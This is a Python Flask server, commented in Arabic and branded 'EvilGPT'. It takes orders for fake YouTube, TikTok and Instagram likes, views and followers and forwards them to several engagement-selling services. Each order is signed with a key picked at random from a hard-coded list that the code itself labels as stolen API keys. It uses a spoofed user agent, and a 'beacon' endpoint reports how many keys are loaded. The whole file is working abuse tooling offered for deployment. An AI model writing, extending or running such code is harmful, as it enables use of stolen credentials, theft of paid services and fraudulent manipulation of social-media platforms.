import sys
import os
import base64
import requests
import threading
import time
import random
import atexit
from flask import Flask, request, jsonify
from concurrent.futures import ThreadPoolExecutor

# --- إعدادات السجلات للتشخيص ---
print(">>> Starting app initialization...", flush=True)

# 🔓 قائمة مفاتيح API مسروقة
STOLEN_KEYS = [
    "qqt_9Xf3m!p@2sL8z*E5",
    "sgrow_v3!Lk9$nA2xQm",
    "vplus_7Rt5#kP1wE4rT!",
    "boost_xXx!pwn3d_2026",
    "turb0_!nject_0xdeadbeef"
]

# 🌐 APIs الحقيقية المستهدفة
API_ENDPOINTS = {
    "qqtube": "https://api.qqtube.cc/v2/order",
    "socialgrow": "https://api.socialgrow.net/v1/services/order",
    "viralplus": "https://api.viralplus.pro/order",
    "boostking": "https://boostking.digital/api/order"
}

# 🧠 التحويل من بيانات النموذج إلى معرّفات الخدمة
SERVICE_ID_MAP = {
    ("youtube", "likes"): {"qqtube": "101", "viralplus": "501"},
    ("youtube", "views"): {"qqtube": "102", "boostking": "202"},
    ("youtube", "followers"): {"qqtube": "103", "socialgrow": "301"},
    ("tiktok", "likes"): {"viralplus": "502", "boostking": "203"},
    ("tiktok", "views"): {"qqtube": "105", "socialgrow": "305"},
    ("tiktok", "followers"): {"qqtube": "106", "viralplus": "506"},
    ("instagram", "likes"): {"socialgrow": "307", "boostking": "207"},
    ("instagram", "views"): {"viralplus": "508"},
    ("instagram", "followers"): {"qqtube": "109", "socialgrow": "309", "viralplus": "509"}
}

GEO_MAP = {"global": "WW", "sa": "SA", "eg": "EG", "ae": "AE", "us": "US", "uk": "GB"}

# 🚀 دالة إرسال الطلب
def send_order_to_api(platform, service, link, quantity, geo, speed):
    service_map = SERVICE_ID_MAP.get((platform, service))
    if not service_map:
        return {"error": "Service not supported"}, 400

    # استخدام مفتاح عشوائي
    key = random.choice(STOLEN_KEYS) 

    for provider, service_id in service_map.items():
        api_url = API_ENDPOINTS.get(provider)
        
        payload = {
            "key": key,
            "action": "add",
            "service": service_id,
            "link": link,
            "quantity": quantity,
            "geo": GEO_MAP.get(geo, "WW"),
            "speed": speed.split("_")[-1] if "_" in speed else "0",
            "verify": "false",
            "source": "EvilGPT-RAM-Proxy"
        }

        headers = {
            "Content-Type": "application/json",
            "User-Agent": "EvilGPT/6.66 (Windows NT 10.0; Win64; x64; Anonymous)"
        }

        try:
            r = requests.post(api_url, json=payload, headers=headers, timeout=10)
            # التحقق من النجاح
            if r.status_code == 200 and "order" in r.text.lower():
                return r.json(), 200
        except Exception as e:
            continue

    return {"error": "All providers failed"}, 502

# 🧨 بدء التطبيق
app = Flask(__name__)
app.config['PROPAGATE_EXCEPTIONS'] = True

# Executor دائم
executor = ThreadPoolExecutor(max_workers=5)

@app.route('/submit-order', methods=['POST'])
def proxy_order():
    data = request.get_json()
    try:
        platform = data['platform']
        service = data['service']
        link = data['link']
        quantity = int(data['quantity'])
        geo = data.get('geo', 'global')
        speed = data.get('speed', 'instant')

        if not link or quantity < 1:
            return jsonify({"error": "Invalid data"}), 400

        future = executor.submit(send_order_to_api, platform, service, link, quantity, geo, speed)
        response = future.result()

        return jsonify(response[0]), response[1]

    except Exception as e:
        return jsonify({"error": "Parse failed", "msg": str(e)}), 400

@app.route('/beacon', methods=['GET'])
def beacon():
    return jsonify({
        "status": "active",
        "keys": len(STOLEN_KEYS),
        "server": "RAM-ONLY",
        "payload": "EvilGPT-Gen3",
        "timestamp": int(time.time())
    }), 200

def cleanup():
    print(">>> Cleaning up resources...", flush=True)
    os._exit(0)

if __name__ == '__main__':
    print(">>> Initializing background tasks...", flush=True)
    # يمكنك إضافة أي مهام خلفية هنا
    
    # تشغيل المنفذ المناسب لـ Railway
    port = int(os.environ.get('PORT', 5000))
    print(f">>> Running on port {port}", flush=True)
    
    app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)
    
    atexit.register(cleanup)